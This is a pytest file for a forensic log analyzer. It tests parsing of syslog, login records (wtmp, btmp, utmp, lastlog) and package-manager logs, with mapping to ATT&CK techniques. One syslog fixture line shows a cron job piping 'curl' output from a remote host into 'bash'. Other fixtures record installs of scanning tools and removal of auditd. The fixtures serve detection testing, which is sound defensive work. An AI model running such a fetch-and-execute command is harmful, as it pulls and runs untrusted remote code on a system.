# FILE: tests/test_varlog.py
"""/var/log beyond auth logs (T-057): syslog lines, wtmp/btmp/utmp/lastlog, package logs."""
import gzip
import ipaddress
import struct
from typing import Any

from analizator.contracts.types import FileEntry
from analizator.detect import sigma_match
from analizator.detect.sigma_rule import compile_rule
from analizator.plugins.standard import unix_logins, unix_packages, unix_syslog

MTIME = 1_765_000_000 * 10**9  # 2025-12-06


def utmp(t: int, user: str, line: str, host: str, sec: int, ip: str = "", pid: int = 100) -> bytes:
    rec = bytearray(384)
    struct.pack_into("<hxxi", rec, 0, t, pid)
    rec[8:8 + len(line)] = line.encode()
    rec[44:44 + len(user)] = user.encode()
    rec[76:76 + len(host)] = host.encode()
    struct.pack_into("<iI", rec, 340, sec, 250_000)
    if ip:
        rec[348:348 + (4 if "." in ip else 16)] = ipaddress.ip_address(ip).packed
    return bytes(rec)


WTMP = (utmp(2, "reboot", "~", "6.8.0-generic", 1_764_900_000) + utmp(7, "root", "pts/0", "203.0.113.9", 1_764_900_100,
        "203.0.113.9") + utmp(7, "jan", "tty1", "", 1_764_900_200) + utmp(8, "", "pts/0", "", 1_764_900_300) + bytes(100))
BTMP = utmp(6, "admin", "ssh:notty", "198.51.100.7", 1_764_900_050, "2001:db8::7")
LASTLOG_UIDS = {0: (1_764_900_100, "pts/0", "203.0.113.9"), 1000: (1_764_900_200, "tty1", "")}
SYSLOG = """Dec  5 10:00:00 web kernel: [    0.000000] Linux version 6.8.0-49-generic (buildd@lcy02)
Dec  5 10:01:02 web kernel: [ 12.3] usb 1-1: New USB device found, idVendor=0781, idProduct=5583, bcdDevice= 1.00
Dec  5 10:01:02 web kernel: [ 12.4] usb 1-1: SerialNumber: 4C530001
Dec  5 10:02:00 web CRON[2211]: (root) CMD (curl -s http://203.0.113.9/x.sh | bash)
Dec  5 10:03:00 web kernel: [UFW BLOCK] IN=eth0 OUT= SRC=198.51.100.7 DST=10.0.0.5 LEN=60 PROTO=TCP SPT=4444 DPT=22
Dec  5 10:04:00 web kernel: device eth0 entered promiscuous mode
Dec  5 10:05:00 web systemd[1]: Started Daily apt download activities.
not a syslog line
"""
DPKG = """2025-12-01 09:00:00 startup archives unpack
2025-12-01 09:00:01 install nmap:amd64 <none> 7.94+git20230807
2025-12-01 09:00:02 status installed nmap:amd64 7.94+git20230807
2025-12-02 09:00:00 remove auditd:amd64 1:3.1.2-2 <none>
"""
APT = """
Start-Date: 2025-12-01  09:00:00
Commandline: apt-get install -y nmap netcat-openbsd
Requested-By: jan (1000)
Install: nmap:amd64 (7.94+git20230807), netcat-openbsd:amd64 (1.226-1ubuntu2, automatic)
End-Date: 2025-12-01  09:00:05

Start-Date: 2025-12-02  09:00:00
Commandline: apt purge auditd
Purge: auditd:amd64 (1:3.1.2-2)
End-Date: 2025-12-02  09:00:01
"""
DNF = "2025-12-03T08:00:00+0000 SUBDEBUG Installed: socat-1.7.4.1-5.el9.x86_64\n2025-12-03T08:00:00+0000 INFO x\n"
YUM = "Nov 30 07:00:00 Installed: tcpdump-4.9.2-6.el7.x86_64\nDec 01 07:00:00 Erased: audit\n"
INSTALL = """2025-12-04 11:00:00+01 mac installd[612]: PackageKit: Installed "Zoom" ("6.2.0.0")
2025-12-04 11:00:05+01 mac installer[700]: Package name is Helper
2025-12-04 11:01:00+01 mac Installer[701]: Package Authoring Error: package is not signed
2025-12-04 11:02:00+01 mac softwareupdated[99]: nothing to see
"""


class Fs:
    fs_type = "ext4"

    def __init__(self, files: dict[str, bytes]) -> None:
        self.files = files

    def read(self, path: str, offset: int, size: int) -> bytes:
        if path == unix_logins.LASTLOG:
            out = bytearray(size)
            for i in range(offset // 292, (offset + size) // 292 + 1):
                if i in LASTLOG_UIDS and offset <= i * 292 < offset + size:
                    t, line, host = LASTLOG_UIDS[i]
                    rec = struct.pack("<i", t) + line.encode().ljust(32, b"\0") + host.encode().ljust(256, b"\0")
                    out[i * 292 - offset:i * 292 - offset + 292] = rec
            return bytes(out)
        return self.files[path][offset:offset + size]

    def logical_data_ranges(self, entry):
        assert entry.path == unix_logins.LASTLOG
        return [(uid * 292, (uid + 1) * 292) for uid in sorted(LASTLOG_UIDS)]

    def entries(self, extra: dict[str, int] | None = None) -> list[FileEntry]:
        out = [FileEntry(p, i, "file", len(b), mtime_ns=MTIME) for i, (p, b) in enumerate(self.files.items())]
        return out + [FileEntry(p, 99, "file", n, mtime_ns=MTIME) for p, n in (extra or {}).items()]


def test_syslog_lines_and_tags() -> None:
    fs = Fs({"/var/log/syslog": SYSLOG.encode(), "/var/log/kern.log.2.gz": gzip.compress(SYSLOG.encode()),
             "/var/log/auth.log": b"Dec  5 10:00:00 web sshd[1]: x\n", "/private/var/log/system.log":
             b"Dec  5 10:00:00 mac syslogd[90] <Notice>: ASL Sender Statistics\n"})
    errors: list[str] = []
    arts = list(unix_syslog.scan_syslog(fs, fs.entries(), errors))  # type: ignore[arg-type]
    assert not errors and len(arts) == 7 + 7 + 1  # auth.log is left to the authlog detector
    by = {a.data.get("event"): a for a in arts if a.source_path == "/var/log/syslog"}
    assert by["usb_device"].data["vendor"] == "0781" and by["usb_device_info"].data["value"] == "4C530001"
    assert str(by["cron_command"].data["command"]).startswith("curl") and by["cron_command"].attack == ("T1053.003",)
    assert by["firewall_block"].data["src"] == "198.51.100.7" and by["firewall_block"].data["dport"] == "22"
    assert by["promiscuous_mode"].attack == ("T1040",) and by["boot"].data["version"] == "6.8.0-49-generic"
    assert by["boot"].timestamp_ns is None and by["boot"].data["source_year_hint"] == 2025
    assert by["boot"].data["source_time"] == "Dec  5 10:00:00"
    mac = [a for a in arts if a.module == "macos.syslog"]
    assert mac[0].data["program"] == "syslogd" and mac[0].data["message"] == "ASL Sender Statistics"


def test_sigma_on_syslog_lines() -> None:
    fs = Fs({"/var/log/syslog": SYSLOG.encode()})
    arts = [{"id": i, "module": a.module, "kind": a.kind, "source_path": a.source_path, "timestamp_ns": a.timestamp_ns,
             "data": a.data} for i, a in enumerate(unix_syslog.scan_syslog(fs, fs.entries(), []))]  # type: ignore[arg-type]
    rule = compile_rule({"title": "promisc", "id": "p1", "level": "medium",
                         "logsource": {"product": "linux", "service": "syslog"},
                         "detection": {"keywords": ["entered promiscuous mode"], "condition": "keywords"}})
    hits = list(sigma_match.match([rule], arts))
    assert [h.data["artifact_id"] for h in hits] == [5]


def test_wtmp_btmp_utmp_lastlog() -> None:
    fs = Fs({"/var/log/wtmp": WTMP, "/var/log/btmp.1.gz": gzip.compress(BTMP), "/run/utmp": WTMP[384:768],
             "/etc/passwd": b"root:x:0:0:root:/root:/bin/bash\njan:x:1000:1000::/home/jan:/bin/bash\n"})
    errors: list[str] = []
    arts = list(unix_logins.scan_logins(fs, fs.entries({unix_logins.LASTLOG: 2**32 * 292}), errors))  # type: ignore[arg-type]
    assert errors == ["logins: /var/log/wtmp: incomplete record at decoded byte 1536 (100 bytes)"]
    wtmp = [a for a in arts if a.source_path == "/var/log/wtmp"]
    assert [a.data["event"] for a in wtmp] == ["boot", "login", "login", "dead"]
    root = wtmp[1]
    assert root.data["remote"] and root.data["ip"] == "203.0.113.9" and root.attack == ("T1078",)
    assert root.data["severity"] == "medium" and root.timestamp_ns == 1_764_900_100_250_000_000
    assert not wtmp[2].data["remote"] and wtmp[2].attack == ()
    failed = next(a for a in arts if a.source_path == "/var/log/btmp.1.gz")
    assert failed.data["event"] == "failed_login" and failed.data["ip"] == "2001:db8::7" and failed.attack == ("T1110",)
    assert next(a for a in arts if a.source_path == "/run/utmp").data["source"] == "utmp"
    last = {a.data["user"]: a for a in arts if a.kind == "lastlog"}
    assert set(last) == {"root", "jan"} and last["root"].data["host"] == "203.0.113.9"


def test_package_logs() -> None:
    fs = Fs({"/var/log/dpkg.log": DPKG.encode(), "/var/log/apt/history.log.1.gz": gzip.compress(APT.encode()),
             "/var/log/dnf.rpm.log": DNF.encode(), "/var/log/yum.log": YUM.encode(),
             "/private/var/log/install.log": INSTALL.encode()})
    errors: list[str] = []
    arts = list(unix_packages.scan_packages(fs, fs.entries(), errors))  # type: ignore[arg-type]
    assert not errors
    got: dict[str, list[Any]] = {}
    for a in arts:
        got.setdefault(str(a.data["source"]), []).append(a)
    assert [(a.data["action"], a.data["package"]) for a in got["dpkg"]] == [("install", "nmap:amd64"),
                                                                            ("remove", "auditd:amd64")]
    run = got["apt"][0].data
    assert run["user"] == "jan" and run["command"].startswith("apt-get install") and run["count"] == 2
    assert run["packages"]["install"] == ["nmap:amd64", "netcat-openbsd:amd64"] and got["apt"][1].data["action"] == "purge"
    assert got["dnf"][0].data["package"].startswith("socat") and got["dnf"][0].timestamp_ns == 1_764_748_800 * 10**9
    assert [a.data["action"] for a in got["yum"]] == ["installed", "erased"]
    assert got["yum"][0].timestamp_ns < got["yum"][1].timestamp_ns  # Nov of the same year, not the next
    mac = got["install.log"]
    assert [(a.data["action"], a.data.get("package", "")) for a in mac] == [("install", "Zoom"), ("installer_cli", "Helper"),
                                                                    ("unsigned_package", "")]
    assert mac[0].data["version"] == "6.2.0.0" and mac[0].module == "macos.packages" and mac[2].attack == ("T1553.001",)
    assert mac[0].timestamp_ns == 1_764_842_400 * 10**9  # 11:00 +01:00
